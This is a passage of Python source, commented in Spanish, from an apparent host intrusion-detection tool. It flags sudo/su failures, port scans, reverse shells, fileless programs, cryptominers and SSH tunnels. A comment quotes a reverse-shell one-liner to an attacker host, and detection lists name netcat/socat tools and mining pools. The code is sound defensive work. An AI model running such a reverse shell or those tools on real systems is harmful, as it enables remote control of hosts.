            user, n, to, how = m.group(2), 1, m.group(1), "su"
        else:
            continue
        e = win.setdefault(user, {"t": now, "fails": 0, "denied": 0, "to": to})
        e["t"], e["to"] = now, to
        e["fails"] += n
        e["denied"] += how == "sudo-denied"
        service = _service_account(user)
        if e.get("fired") or not (service or e["denied"] or e["fails"] >= LOCAL_AUTH_THRESHOLD):
            continue
        e["fired"] = True
        sev = "high" if service else "med"
        why = (tr("a service account does not type passwords: trying sudo or su is what someone who got in through "
                  "an application does") if service else
               tr("an account outside sudoers trying to become {to}", to=to) if e["denied"] else
               tr("several wrong passwords to become {to}: a typo is one or two", to=to))
        out.append({"sev": sev, "kind": "local_auth_failure",
                    "detail": tr("{user} failed to become {to} with {how} ({n} wrong password(s), {d} denied)",
                                 user=user, to=to, how="su" if how == "su" else "sudo", n=e["fails"], d=e["denied"]),
                    "why": why, "target": {"user": user, "to": to, "denied": e["denied"]},
                    "fp_key": f"local_auth_failure|{user}|{to}"})
    _win_write("local_auth", win)
    return out


def _scan_from_nft() -> dict[str, set[int]] | None:
    """ip → {puertos tocados} según los sets de pista del kernel (inet arx scan4/6).

    La regla `tcp flags & (syn|ack) == syn → add @scanN { saddr . dport }` registra
    CADA SYN entrante, incluso contra puertos cerrados (no hace falta que nazca un
    socket): es la pista fiable para -sS y la que no pierde carreras contra servicios
    que cierran rápido. La ventana la mantiene el propio set (timeout 10m).
    Devuelve None si nftables no está disponible (el llamador degrada a procfs).
    """
    hits: dict[str, set[int]] = {}
    found = False
    for setname in ("scan4", "scan6"):
        raw = nftnl.set_elements(setname)  # por netlink: ni un proceso `nft` por cada lectura
        if raw is nftnl.ABSENT:
            continue  # la tabla aún no existe (primeros barridos): no es un error
        if raw is not None:
            found = True
            for e in raw:
                k = nftnl.scan_key(e["key"], setname.endswith("6"))
                if k:
                    hits.setdefault(k[0], set()).add(k[1])
            continue
        if not runcmd.tool("nft"):  # el kernel no contesta y no hay con qué preguntarle
            continue
        try:
            r = runcmd.run(["nft", "list", "set", "inet", "arx", setname],
                               capture_output=True, text=True, timeout=10)
        except (OSError, subprocess.TimeoutExpired):
            continue
        if r.returncode != 0:
            continue
        found = True
        for m in re.finditer(r"([0-9a-fA-F.:]+)\s*\.\s*(\d+)", r.stdout):
            hits.setdefault(m.group(1), set()).add(int(m.group(2)))
    return hits if found else None


# La pista de escaneo se lee en cada barrido (por netlink: no cuesta un proceso). Leerla cada 60 s dejaba un escaneo sin
# bloquear hasta ~90 s (lab systemd de la CI, v0.0.9.1: fallaba a veces). El mínimo solo frena los barridos que disparan
# los eventos, para que no la relean varias veces por segundo.
SCAN_EVERY_S = 10
_scan_read: dict = {"at": None, "nft": False}


# Sin nftables, a qué puertos cerrados llama cada origen lo cuenta un programa del núcleo (origin, `tcp_send_reset`). La
# tabla de Arx puede no estar todavía en los primeros barridos: hasta SCAN_NO_NFT seguidos sin ella no se carga.
SCAN_NO_NFT = 3
_scan_closed = {"without": 0}


def _closed_ports(nft: bool) -> dict[str, set[int]]:
    """{ip: puertos cerrados a los que ha llamado desde la última vez}, o nada si nftables ya lleva esa cuenta."""
    from arx.modules import origin
    if nft:
        if _scan_closed["without"]:
            _scan_closed["without"] = 0
            origin.stop_closed()
        return {}
    _scan_closed["without"] += 1
    if _scan_closed["without"] >= SCAN_NO_NFT or not runcmd.tool("nft"):
        if not origin.watching("closed"):
            origin.start(("closed",))
        return origin.closed_ports() or {}
    return {}


def _witness_ips() -> set[str]:
    try:
        from arx.modules import witness
        return witness.peer_ips()
    except Exception:  # noqa: BLE001
        return set()


def detect_port_scan(conns: list[dict] | None = None, now: float | None = None,
                     listen_ports: set[int] | None = None) -> list[dict]:
    """Una IP que toca muchos puertos locales distintos en poco tiempo = escaneo.

    Primario: la pista nft del kernel (`_scan_from_nft`) — ve SYNs aunque el puerto
    esté cerrado. Fallback (host sin nftables): ventana sobre /proc/net/tcp y, de los puertos
    cerrados, los que cuenta el núcleo (`_closed_ports`).
    Nunca señala loopback ni las IPs propias del host.
    """
    now = now if now is not None else time.time()
    last = _scan_read["at"]
    if _scan_read["nft"] and last is not None and 0 <= now - last < SCAN_EVERY_S:
        return []  # leída hace un momento (un barrido disparado por un evento): su aviso ya salió (se deduplica)
    own = recon.local_ips() | _witness_ips()   # el testigo llama desde fuera a todos los puertos (rc10, 4b)
    hits = _scan_from_nft()
    _scan_read.update(at=now, nft=hits is not None)  # sin nft (o sin tabla aún) no hay pausa: el respaldo corre cada barrido
    closed = _closed_ports(nft=hits is not None)
    if hits is not None:
        events = []
        for ip, ports in sorted(hits.items()):
            if ip in own or len(ports) < SCAN_THRESHOLD:
                continue
            events.append({
                "sev": "high", "kind": "port_scan",
                "detail": tr("scan from {ip} (≥{SCAN_THRESHOLD} ports in 10 min, kernel trail)",
                             ip=ip, SCAN_THRESHOLD=SCAN_THRESHOLD),
                "fp_key": f"port_scan|escaneo desde {ip} (≥{SCAN_THRESHOLD} puertos en 10 min, pista kernel)",
                "why": tr("reconnaissance ahead of an attack: nobody legitimate touches this many "
                          "ports"),
                "target": {"ip": ip, "ports": len(ports)},   # 02-H3: cuántos puertos tocó, según el núcleo
            })
        return events
    # ── sin nftables: las conexiones aceptadas en puertos en escucha y las que el núcleo rechazó en los cerrados ──
    # (las sesiones salientes tienen puerto local efímero y nunca cuentan)
    conns = recon.collect_connections() if conns is None else conns
    if listen_ports is None:
        listen_ports = set()
        for p in recon.collect_ports():
            try:
                listen_ports.add(int(str(p.get("local", "")).rsplit(":", 1)[-1]))
            except (ValueError, IndexError):
                continue
    from arx.modules.response import netmem
    completed = netmem._COMPLETED
    win = _prune(_win_read("scan", {}), now, SCAN_WINDOW_S)
    for c in conns:
        ip = c.get("remote_ip", "")
        if not ip or ip in own or c.get("local_port") not in listen_ports:
            continue
        e = win.setdefault(ip, {"t": now, "ports": []})
        e["t"] = now
        if c["local_port"] not in e["ports"]:
            e["ports"].append(c["local_port"])
        if c.get("state") in completed and c["local_port"] not in e.setdefault("done", []):
            e["done"].append(c["local_port"])
    for ip, ports in closed.items():
        if ip in own or ipaddress.ip_address(ip).is_loopback:
            continue
        e = win.setdefault(ip, {"t": now, "ports": []})
        e["t"] = now
        e["ports"] += [p for p in sorted(ports) if p not in e["ports"]][:max(0, SCAN_PORTS_KEEP - len(e["ports"]))]
    events = []
    for ip, e in win.items():
        sure = len(e.get("done") or ()) >= SCAN_THRESHOLD     # en tantos puertos, con la conexión completada
        if len(e["ports"]) >= SCAN_THRESHOLD and (not e.get("fired") or (sure and not e.get("sure"))):
            e.update(fired=True, sure=sure)
            events.append({
                "sev": "high", "kind": "port_scan",
                "detail": tr("scan from {ip} (≥{SCAN_THRESHOLD} ports in 10 min)",
                             ip=ip, SCAN_THRESHOLD=SCAN_THRESHOLD),
                "fp_key": f"port_scan|escaneo desde {ip} (≥{SCAN_THRESHOLD} puertos "
                          f"{'aceptados' if sure else 'tocados'} en 10 min)",
                "why": tr("reconnaissance ahead of an attack: nobody legitimate touches this many "
                          "ports"),
                "target": {"ip": ip, "ports": len(e["ports"]), "handshake" if sure else "unconfirmed": True},
            })
    _win_write("scan", win)
    return events


# ── reverse shell: intérprete con socket de red saliente (cierra GAP L6) ──────
# Un shell o una navaja de red (nc/socat) que POSEE un socket TCP establecido hacia
# un peer remoto es la firma del reverse shell (`bash -i >& /dev/tcp/atacante/4444`):
# un shell de login legítimo habla con sshd por un pty, nunca por un socket TCP propio,
# así que un bash/sh/nc con conexión de red es casi siempre C2. Los intérpretes de
# propósito general (python, perl, php) los juzga la detección por comportamiento
# (W3, 0.1.0): aquí se prefiere no dar falsos positivos.
SHELL_EXES = {"bash", "sh", "dash", "zsh", "ash", "busybox",
              "nc", "ncat", "netcat", "socat"}
# W3 (0.1.0): servidores que no lanzan intérpretes conectados a internet. Un proceso con su entrada/salida en un socket
# saliente que desciende de uno de estos es la webshell que abrió una shell remota.
_SERVER_RE = re.compile(r"^(?:nginx|apache2|httpd|lighttpd|caddy|php-fpm[0-9.]*|uwsgi|gunicorn|tomcat[0-9]*|java|unitd|"
                        r"haproxy|postgres|mysqld|mariadbd|redis-server|mongod|smbd|vsftpd|proftpd)$")


def _proc_exe_name(pid: int) -> str:
    try:
        return os.path.basename(os.readlink(f"/proc/{pid}/exe").removesuffix(" (deleted)"))
    except OSError:
        return ""


def _proc_ppid(pid: int) -> int | None:
    try:
        with open(f"/proc/{pid}/stat", encoding="utf-8", errors="replace", newline="\n") as f:
            return int(f.read().rsplit(")", 1)[1].split()[1])
    except (OSError, ValueError, IndexError):
        return None


def _proc_cgroup(pid: int) -> str:
    from arx.modules import proctable   # 0.1.2 (04-M5): una lectura por barrido
    for line in textlines((proctable.cgroup_text(pid) or "")):
        if line.startswith("0::"):
            return line.strip()[3:].strip("/")
    return ""


def _revshell_context(pid: int) -> tuple[str, str]:
    """(dónde, gravedad) de un proceso que hace de shell remota: crit si lo lanzó un servicio, un servidor de red o
    vive en un contenedor; high en una sesión interactiva (alguien que ya entró) o si no se sabe."""
    from arx.modules import containers
    cg = _proc_cgroup(pid)
    if containers.verify(pid, containers.identify(cg)):  # W2: el mismo clasificador, con pruebas si es delegado
        return tr("inside a container"), "crit"
    cur, seen = pid, set()
    for _ in range(10):
        cur = _proc_ppid(cur)
        if not cur or cur <= 1 or cur in seen:
            break
        seen.add(cur)
        name = _proc_exe_name(cur)
        if _SERVER_RE.match(name):
            return tr("launched by {name}", name=name), "crit"
    if cg.startswith(("system.slice/", "arx.slice/")) and cg.endswith(".service"):
        return tr("in service {unit}", unit=cg.rsplit("/", 1)[-1]), "crit"
    if cg.startswith("user.slice/"):
        return tr("in an interactive session"), "high"
    return tr("origin unknown"), "high"


_RUNTIME_RE = re.compile(r"^(?:runc|crun|containerd-shim.*|conmon|docker-init|dockerd|containerd)$")


def fileless_items(proc_root: str = "/proc") -> list[str]:
    """Rutas de los ejecutables borrados que siguen corriendo (nunca memfd): lo que la base aprende mientras se aprende
    (el agente de un proveedor que se actualiza borrando su binario es así)."""
    return sorted({f["target"]["exe"] for f in detect_fileless(proc_root) if f["target"].get("fileless") == "deleted"})


def detect_fileless(proc_root: str = "/proc", known=()) -> list[dict]:
    """W3 (0.1.0): programas que corren sin fichero en disco.
    · desde memoria (memfd_create + execve): crit. Lo legítimo conocido es el `memfd:runc_cloned` de los runtimes de
      contenedores (runc se re-ejecuta desde memoria al arrancar un contenedor);
    · desde un ejecutable que se borró y no volvió: high. Si la ruta volvió a existir (vista desde la raíz del propio
      proceso, que en un contenedor es la suya), es una actualización pendiente de reinicio: no se avisa.
    Se agrupa por programa: varios procesos del mismo implante son un aviso."""
    groups: dict[tuple, list[int]] = {}
    from arx.modules import proctable, safepath
    live = proc_root == "/proc"   # 0.1.2 (04-M5): la pasada única del barrido
    try:
        entries = [str(p) for p in proctable.pids()] if live else os.listdir(proc_root)
    except OSError:
        return []
    for name in entries:
        if not name.isdigit():
            continue
        try:
            link = proctable.exe_link(int(name)) if live else os.readlink(f"{proc_root}/{name}/exe")
        except OSError:
            continue
        if link is None:
            continue
        path = link.removesuffix(" (deleted)")
        pid = int(name)
        if path.startswith("/memfd:"):
            if "runc_cloned" in path or _RUNTIME_RE.match(_proc_exe_name(_proc_ppid(pid) or 0) or ""):
                continue
            kind = "memfd"
        elif link.endswith(" (deleted)") and safepath.gone_as(f"{proc_root}/{name}/root", path):
            if path in known:
                continue  # aprendido (o aceptado): un borrado que ya era así al aprender
            kind = "deleted"
        else:
            continue
        groups.setdefault((kind, path), []).append(pid)
    from arx.modules import execwatch  # perezoso: el nacimiento distingue al dueño de un pid reutilizado
    events = []
    for (kind, path), pids in sorted(groups.items()):
        pids = sorted(pids)
        births = {str(p): st[1] for p in pids if (st := execwatch._stat(p))}
        memfd = kind == "memfd"
        events.append({
            "sev": "crit" if memfd else "high", "kind": "fileless_exec",
            "detail": (tr("program running from memory, with no file on disk: {path} (pid {v})", path=path,
                          v=", ".join(map(str, pids))) if memfd else
                       tr("program still running after its file was deleted: {path} (pid {v})", path=path,
                          v=", ".join(map(str, pids)))),
            "why": (tr("running a program straight from memory leaves nothing on disk to find: it is how implants "
                       "hide") if memfd else
                    tr("deleting its own executable after starting is how a dropper hides; an update would have "
                       "put the file back")),
            "target": {"exe": path, "pids": pids, "fileless": kind, **({"births": births} if births else {})},
            "fp_key": f"fileless_exec|{path}",
            # lo borrado se puede aceptar; lo que corre desde memoria, nunca (su nombre lo elige quien lo crea)
            **({} if memfd else {"set": "fileless", "item": path}),
        })
    return events


# ── criptomineros (W3, 0.1.0) ────────────────────────────────────────────────
# Lo primero que instala quien entra en un servidor expuesto. Tres señales, de más a menos segura:
#   · la línea de órdenes de un minero (pool stratum, --donate-level, nombres de pools conocidos) → crit al verlo;
#   · el nombre de un minero o de un malware minero conocido (xmrig, kinsing, kdevtmpfsi…) → crit;
#   · CPU sostenida (≥ MINER_CPU de un núcleo en MINER_SWEEPS barridos seguidos) de un programa que no es de ningún
#     paquete → high. En un contenedor solo cuentan las dos primeras: allí la CPU alta es normal y el paquete del
#     host no dice nada (W2 traerá la base por imagen).
# Señales fuertes (el protocolo y las opciones de un minero) y débiles (un nombre de minero o de pool en cualquier
# argumento). Las débiles no cuentan para un programa compartido o de un paquete: `grep xmrig /var/log/syslog` del
# administrador, o un backend de PostgreSQL con «xmrig» como usuario en su título (revisión de seguridad de la fase 1).
_MINER_ARGS = re.compile(r"stratum\+(?:tcp|ssl|tls)://|--donate-level|--randomx|--cpu-max-threads-hint", re.I)
_MINER_WORDS = re.compile(r"\b(?:xmrig|cryptonight|nicehash|minexmr|supportxmr|moneroocean|c3pool|hashvault|nanopool|"
                          r"2miners|f2pool|herominers)\b", re.I)
_MINER_NAMES = re.compile(r"^(?:xmrig.*|xmr-stak.*|cpuminer.*|minerd|ccminer|t-rex|nbminer|lolminer|phoenixminer|"
                          r"kdevtmpfsi|kinsing|dbused)$", re.I)
MINER_CPU = 0.75
MINER_SWEEPS = 3
_cpu_seen: dict[tuple, dict] = {}       # (pid, arranque) → {ticks, at, streak, marked}
# rc7 (CPU en reposo): un proceso ya visto en un cgroup que no gastó CPU desde el barrido anterior no puede pasar de
# MINER_CPU: no se relee su /proc/<pid>/stat (en reposo, casi ninguno). Cada FULL_EVERY barridos se relee todo, también
# el cgroup de cada proceso (uno que se muda a otro cgroup para minar no se esconde tras el tranquilo que dejó; un pid
# reutilizado no hereda lo de otro), y lo nuevo se mira siempre. Lo que se saltó no pierde nada: su tasa es la media
# desde la última lectura.
_pid_key: dict[int, tuple] = {}          # pid → (pid, arranque) de lo ya visto
_cg_cpu: dict[str, tuple] = {}           # cgroup → (usage_usec, monotonic) de la última lectura
_miner_sweeps = [0]
FULL_EVERY = 10
CG_ROOT = "/sys/fs/cgroup"
PREFILTER_PROC = "/proc"                 # el prefiltro por cgroup, solo sobre el /proc de verdad (las pruebas lo mueven)


def _cgroup_rate(cg: str, now: float, cache: dict) -> float | None:
    """Núcleos que gastó el cgroup desde la última lectura; None si no se puede saber (se mira el proceso)."""
    if cg in cache:
        return cache[cg]
    from arx.modules import selfprotect
    rate = None
    try:   # desde la copia del árbol: un cpu.stat tapado no esconde lo que gasta
        usage = int(selfprotect._cg_text(f"{CG_ROOT}/{cg}/cpu.stat").split("\n", 1)[0].split()[1])
        prev = _cg_cpu.get(cg)
        _cg_cpu[cg] = (usage, now)
        if prev and now > prev[1]:
            rate = (usage - prev[0]) / 1e6 / (now - prev[1])
    except (OSError, ValueError, IndexError):
        rate = None
    cache[cg] = rate
    return rate
_verified_cache = memo.Memo(ttl=3600.0, retry=5.0, retry_max=300.0)   # (ruta, cómo está el fichero) → verificado


def _verified_exe(exe: str, now: float | None = None, pid: int | None = None, proc_root: str = "/proc") -> bool | None:
    """¿Es el de un paquete firmado, sin cambios? Con el pid, lo que corre ese proceso y no solo lo que hay en su ruta.
    Recordado por la ruta Y cómo está el fichero (otro binario en la misma ruta se vuelve a mirar). None si ahora no se
    puede saber (sin base de paquetes, un error): no se recuerda, y quien lo usa no decide con eso (espera al barrido
    siguiente)."""
    from arx.modules import exeid, fusefence
    if exeid.another(pid, exe, proc_root):
        return False
    st = fusefence.safe_stat(exe)
    if st is None:
        return None

    def check():
        from arx.modules import provenance
        if not provenance.available():
            return memo.UNKNOWN
        return bool(provenance.verify_file(exe).get("verified"))
    return _verified_cache.get((exe, *statsig.settling(st)), check, None)


_SSH_BINARIES = ("/usr/bin/ssh", "/bin/ssh", "/usr/local/bin/ssh", "/usr/bin/dbclient", "/usr/sbin/dbclient")
_ssh_ids: dict = {}


def ssh_identity(exe: str) -> str | None:
    """Revisión S13: «ssh» o «dbclient» si el fichero ES el cliente del sistema aunque se llame de otra forma (el mismo
    inodo, o el mismo contenido: una copia en /tmp/.k), por su identidad y no por su nombre. En caché."""
    base = os.path.basename(exe or "")
    if base in ("ssh", "autossh", "dbclient"):
        return base
    try:
        st = os.stat(exe)
    except OSError:
        return None
    key = (exe, statsig.settling(st))
    if key in _ssh_ids:
        return _ssh_ids[key]
    found = None
    for ref in _SSH_BINARIES:
        try:
            rs = os.stat(ref)
        except OSError:
            continue
        if (rs.st_dev, rs.st_ino) == (st.st_dev, st.st_ino) or \
                (rs.st_size == st.st_size and _sha256_file(ref) == _sha256_file(exe)):
            found = "dbclient" if ref.endswith("dbclient") else "ssh"
            break
    if len(_ssh_ids) > 512:
        _ssh_ids.clear()
    _ssh_ids[key] = found
    return found


def _sha256_file(path: str) -> str | None:
    import hashlib
    h = hashlib.sha256()
    try:
        with open(path, "rb") as f:
            while chunk := f.read(1 << 20):
                h.update(chunk)
    except OSError:
        return None
    return h.hexdigest()


_ssh_learn: list[str] = []


def take_ssh_learn() -> list[str]:
    out = sorted(set(_ssh_learn))
    _ssh_learn.clear()
    return out


def _box_label(pid: int) -> dict | None:
    from arx.modules import containers, sweepcache

    def now():
        box = containers.identify(_proc_cgroup(pid))
        box = containers.verify(pid, box) if box else None
        return containers.labelled(box) if box else None
    label = sweepcache.memo(("box_label", pid), now)
    return dict(label) if label else None


def _boxed(pid: int, exe: str) -> tuple[str, str]:
    """(el contenedor en el que corre o "", su programa): el mismo programa en dos contenedores son dos hallazgos."""
    label = _box_label(pid)
    return (str(label["name"]) if label else ""), exe


def _said_box(inside: str, pids: list[int]):
    """(cómo se dice en el detalle, lo que se añade al hallazgo) del contenedor en el que corren esos procesos."""
    if not inside:
        return (lambda text: text), {}
    from arx.modules import containers
    label = next((b for p in pids if (b := _box_label(p)) and b["name"] == inside), {"name": inside})
    return (lambda text: tr("{detail} · container {container}", detail=text, container=containers.describe(label))), \
        {"container": label}


def detect_miners(now: float | None = None, proc_root: str = "/proc", known=(), services=(), ssh_known=(),
                  ssh_learning: bool = False) -> list[dict]:
    """`known`: programas que alguien aceptó como CPU alta normal (`cpu_heavy`). Solo la CPU (sin nombre ni línea de
    órdenes de minero) es una sospecha: se avisa (med, Tier 0) y se puede aceptar; nunca se suspende por ella sola
    (revisión de la fase 1: un servicio en Go o Java de /opt, un ffmpeg estático o una compilación cargada).

    En la misma lectura (una vez en la vida de cada proceso), las herramientas de intruso (ttp.py): túneles, escáneres,
    fuerza bruta, kits de escalada, robo de credenciales, implantes y borrado de huellas. `services`: las unidades de
    la base (un túnel que el administrador ya tenía como servicio al sellar es suyo)."""
    from arx.modules import response
    known = set(known or ())
    tools: dict[str, dict] = {}
    now = time.monotonic() if now is None else now
    from arx.modules import proctable
    live = proc_root == PREFILTER_PROC
    try:
        hz = os.sysconf("SC_CLK_TCK") or 100
        entries = [str(p) for p in proctable.pids()] if live and proc_root == "/proc" else os.listdir(proc_root)
    except (OSError, ValueError):
        return []
    alive, hits = set(), {}
    _miner_sweeps[0] += 1
    full = not live or _miner_sweeps[0] % FULL_EVERY == 1
    rates: dict = {}
    wire: set = set()
    if live:   # 0.1.2 · lim-red (L2-5): los clientes SSH que dijo el cable (se miran otra vez, una vez cada uno)
        try:
            from arx.modules import netcover
            wire = netcover.ssh_wire_pids() if netcover._ssh_wire else set()
        except Exception:  # noqa: BLE001
            wire = set()
    for name in entries:
        if not name.isdigit():
            continue
        pid = int(name)
        old = _pid_key.get(pid)
        prev = _cpu_seen.get(old) if old else None
        if prev is not None and not full and prev.get("cg") is not None and pid not in wire:
            r = _cgroup_rate(prev["cg"], now, rates)
            if r is not None and r < MINER_CPU and not prev.get("marked") and not prev.get("tool"):
                alive.add(old)          # vivo y en un cgroup tranquilo: ni CPU ni nada nuevo que mirar
                prev["streak"] = 0
                continue
        try:
            if proc_root == "/proc":   # 0.1.2 (04-M5): el stat de la pasada única
                rest = proctable.stat_fields(pid)
                if rest is None:
                    continue
            else:
                with open(f"{proc_root}/{name}/stat", encoding="utf-8", errors="replace", newline="\n") as fh:
                    rest = fh.read().rsplit(")", 1)[1].split()
            ticks, start = int(rest[11]) + int(rest[12]), int(rest[19])
        except (OSError, ValueError, IndexError):
            continue
        key = (pid, start)
        alive.add(key)
        _pid_key[pid] = key
        seen = _cpu_seen.get(key)
        if seen is None:  # primera vez: el nombre y la línea de órdenes, una sola vez en la vida del proceso
            seen = _cpu_seen[key] = {"ticks": ticks, "at": now, "streak": 0, "marked": None,
                                     "cg": _proc_cgroup(pid) if live else None}
            if live:
                _cgroup_rate(seen["cg"], now, rates)   # la primera lectura de su cgroup: la referencia del siguiente
            try:
                exe = os.readlink(f"{proc_root}/{name}/exe").removesuffix(" (deleted)")
                with open(f"{proc_root}/{name}/cmdline", "rb") as fh:
                    raw = fh.read(4096)
            except OSError:
                continue
            argv = [a.decode("utf-8", "replace") for a in raw.rstrip(b"\0").split(b"\0")] if raw else []
            cmd = " ".join(argv)
            seen["exe"] = exe
            if _MINER_ARGS.search(cmd) or (_MINER_WORDS.search(cmd) and not response.shared_exe(exe)
                                           and _verified_exe(exe, now, pid, proc_root) is False):
                seen["marked"] = tr("its command line names a miner or a mining pool")
            elif _MINER_NAMES.match(os.path.basename(exe)):
                seen["marked"] = tr("it is a known miner")
            elif (tool := _classify_tool(pid, exe, argv, proc_root)) and not response._is_own_process(pid):
                seen["tool"] = _tool_context(pid, tool, services, proc_root)
            if _ssh_like(exe, argv) and ssh_identity(exe):   # S13: el puerto real del SSH de esta cuenta
                _note_ssh_port(pid, argv, proc_root)
            if seen["marked"] and not response._is_own_process(pid):  # lo inequívoco, en el mismo barrido
                hits.setdefault(_boxed(pid, exe), {"pids": [], "sev": "crit", "why": seen["marked"],
                                                  "rate": 0.0})["pids"].append(pid)
            if seen.get("tool"):
                tools.setdefault(_boxed(pid, exe), {**seen["tool"], "pids": []})["pids"].append(pid)
            continue
        dt = now - seen["at"]
        if full and live:
            seen["cg"] = _proc_cgroup(pid)
            _cgroup_rate(seen["cg"], now, rates)
        rate = (ticks - seen["ticks"]) / hz / dt if dt > 0 else 0.0
        seen.update(ticks=ticks, at=now, streak=seen["streak"] + 1 if rate >= MINER_CPU else 0, rate=rate)
        exe = seen.get("exe") or ""
        if not exe or response._is_own_process(pid):
            continue
        if pid in wire and not seen.get("tool") and not seen.get("wired"):
            seen["wired"] = True   # L2-5: el cable dijo SSH después de su primera lectura
            try:
                with open(f"{proc_root}/{name}/cmdline", "rb") as fh:
                    raw = fh.read(4096)
                argv = [a.decode("utf-8", "replace") for a in raw.rstrip(b"\0").split(b"\0")] if raw else []
                if (tool := _classify_tool(pid, exe, argv, proc_root, wire=True)):
                    seen["tool"] = _tool_context(pid, tool, services, proc_root)
            except OSError:
                pass
        if seen.get("tool"):   # mientras viva, cada barrido (como un minero reconocido)
            tools.setdefault(_boxed(pid, exe), {**seen["tool"], "pids": []})["pids"].append(pid)
        if seen["marked"]:
            hits.setdefault(_boxed(pid, exe), {"pids": [], "sev": "crit", "why": seen["marked"],
                                              "rate": rate})["pids"].append(pid)
        elif seen["streak"] >= MINER_SWEEPS and exe not in known and not _in_a_container(_proc_cgroup(pid), pid) \
                and _verified_exe(exe, now, pid, proc_root) is False:
            hits.setdefault(_boxed(pid, exe), {
                "pids": [], "sev": "med", "why": tr("sustained CPU from a program that is not from any package"),
                "rate": rate, "heuristic": True})["pids"].append(pid)
    for key in set(_cpu_seen) - alive:
        _cpu_seen.pop(key, None)
    for pid in [p for p, k in _pid_key.items() if k not in _cpu_seen]:
        _pid_key.pop(pid, None)
    from arx.modules import execwatch
    out = []
    for (inside, exe), h in sorted(hits.items()):
        pids = sorted(h["pids"])
        said, box = _said_box(inside, pids)
        births = {str(p): st[1] for p in pids if (st := execwatch._stat(p))}
        out.append({
            "sev": h["sev"], "kind": "cryptominer",
            "detail": said(tr("probable cryptominer: {exe} (pid {v}, {cpu} % of a core): {why}", exe=exe,
                              v=", ".join(map(str, pids)), cpu=round(100 * h["rate"]), why=h["why"])), **box,
            "why": tr("mining on a server that is not yours burns its CPU and is the first thing intruders install"),
            "target": {"exe": exe, "pids": pids, **({"births": births} if births else {}),
                       **({"heuristic": True} if h.get("heuristic") else {"rule": "miner"})},   # 02-H3: su prueba
            "fp_key": f"cryptominer|{exe}" + (f"|{inside}" if inside else ""),
            **({"set": "cpu_heavy", "item": exe} if h.get("heuristic") else {})})
    ssh_known = set(ssh_known or ())
    for (inside, exe), t in sorted(tools.items()):
        if t.get("skip"):
            continue
        ssh_item = None
        if t.get("ssh"):
            # revisión O12: autossh -NR o ssh -ND de una cuenta (o de una unidad nueva con su usuario) son a menudo
            # legítimos: se avisa y se aprende por cuenta y destino, sin suspender; la historia de la cuenta decide
            ssh_item = f"{t.get('user') or '?'}|{t.get('unit') or '-'}|{t['ssh']}"
            if ssh_item in ssh_known:
                continue
            from arx.modules import intrusion
            # ronda 3 (S-N3): un ssh -R desde una cuenta de persona no se aprende en silencio, ni aprendiendo; verificación
            # final (N3): tampoco desde una cuenta de servicio (un webshell de www-data con ssh -fNR)
            loud = t.get("reverse") and t.get("user") and intrusion.privilege(t["user"]) in ("user", "service")
            if ssh_learning and not loud:
                _ssh_learn.append(ssh_item)
                continue
            t = {**t, "alert_reason": t.get("alert_reason") or
                 tr("an SSH tunnel is often a legitimate one (autossh to a bastion, a SOCKS proxy): it is said and "
                    "learned, not stopped; with another signal in that account's story, the account is contained. "
                    "If it is yours: arx accept")}
        pids = sorted(t["pids"])
        births = {str(p): st[1] for p in pids if (st := execwatch._stat(p))}
        said, box = _said_box(inside, pids)
        out.append({
            "sev": t["sev"], "kind": "attack_tool",
            "detail": said(tr("intruder tool: {exe} (pid {v}, {who}): {why}", exe=exe, v=", ".join(map(str, pids)),
                              who=t["who"], why=t["why"])), **box,
            "why": tr("tunnels, scanners, brute forcers, privilege-escalation kits, credential stealers, implants and "
                      "log wipers are what an intruder runs after getting in; no service and no normal account "
                      "runs them on a server"),
            "target": {"exe": exe, "pids": pids, "category": t["category"], "user": t.get("user"),
                       "context": t["context"], "unambiguous": t["unambiguous"],
                       **({"births": births} if births else {}),
                       **({"unit": t["unit"]} if t.get("unit") else {}),
                       **({"alert_only": True, "alert_reason": t["alert_reason"]} if t.get("alert_reason") else {})},
            "fp_key": f"attack_tool|{t['category']}|{exe}" + (f"|{inside}" if inside else ""),
            **({"set": "ssh_tunnels", "item": ssh_item} if ssh_item else {})})
    return out


def _ssh_behavior(pid: int, proc_root: str = "/proc") -> list[str]:
    """0.1.2 · lim-red (L2-5): lo que HACE un cliente SSH (que el cable dijo que lo es), sin mirar sus opciones: sockets
    en escucha suyos (-L, -D) y conexiones a más destinos que su servidor (-D, o -R entregando a servicios locales)."""
    try:
        mine = {link[8:-1] for fd in os.listdir(f"{proc_root}/{pid}/fd")
                if (link := os.readlink(f"{proc_root}/{pid}/fd/{fd}")).startswith("socket:[")}
    except OSError:
        return []
    listen, peers = 0, set()
    for name in ("tcp", "tcp6"):
        try:
            with open(f"{proc_root}/{pid}/net/{name}", encoding="ascii", errors="replace", newline="\n") as fh:
                next(fh, None)
                for line in fh:
                    f = line.split()
                    if len(f) < 10 or f[9] not in mine:
                        continue
                    if f[3] == "0A":
                        listen += 1
                    elif f[3] == "01":
                        peers.add(f[2])
        except OSError:
            continue
    out = []
    if listen:
        out.append(tr("it listens on {n} local port(s) of its own (a -L/-D forward)", n=listen))
    if len(peers) > 1:
        out.append(tr("it talks to {n} destinations besides its SSH server (it forwards)", n=len(peers) - 1))
    return out


def _classify_tool(pid: int, exe: str, argv: list, proc_root: str = "/proc", wire: bool = False) -> dict | None:
    """ttp.classify con lo que solo sabe el host (ronda 3, S13): el programa de verdad tras el cargador ELF, la identidad
    del fichero de ssh, una copia retocada que se sigue llamando «ssh» (argv[0] o comm) con -N y un reenvío, y el
    ~/.ssh/config de esa cuenta (RemoteForward, SessionType none) para el destino al que va."""
    from arx.modules import ttp
    real, args = ttp.real_program(exe, argv)
    ident = ssh_identity(real) if _ssh_like(real, args) else None
    if ident is None and _ssh_like(real, args):
        comm = _read_text(f"{proc_root}/{pid}/comm").strip()
        flags, valued = ttp._ssh_options([str(a) for a in args])
        if (os.path.basename(str(args[0] if args else "")) == "ssh" or comm == "ssh") and "N" in flags and \
                any(v[0] in "RLDw" for v in valued):
            ident = "ssh"
    if ident is None and wire:
        # 0.1.2 · lim-red (L2-5): una copia retocada que además cambia de nombre y de comm: el cable dice que es SSH
        ident = "ssh"
    if ident in ("ssh", "autossh"):
        extra = _ssh_config_opts(pid, args, proc_root)
        if extra:
            args = [args[0], *[x for o in extra for x in ("-o", o)], *args[1:]]
    hit = ttp.classify(real, args, ssh_as=ident)
    if hit is None and wire:
        acts = _ssh_behavior(pid, proc_root)   # sus opciones pueden estar renombradas: lo que hace, no
        if acts:
            hit = {**ttp._hit("tunnel", os.path.basename(real or exe or "?"), False,
                              tr("an SSH client (by its protocol on the wire) that tunnels: {what}", what="; ".join(acts))),
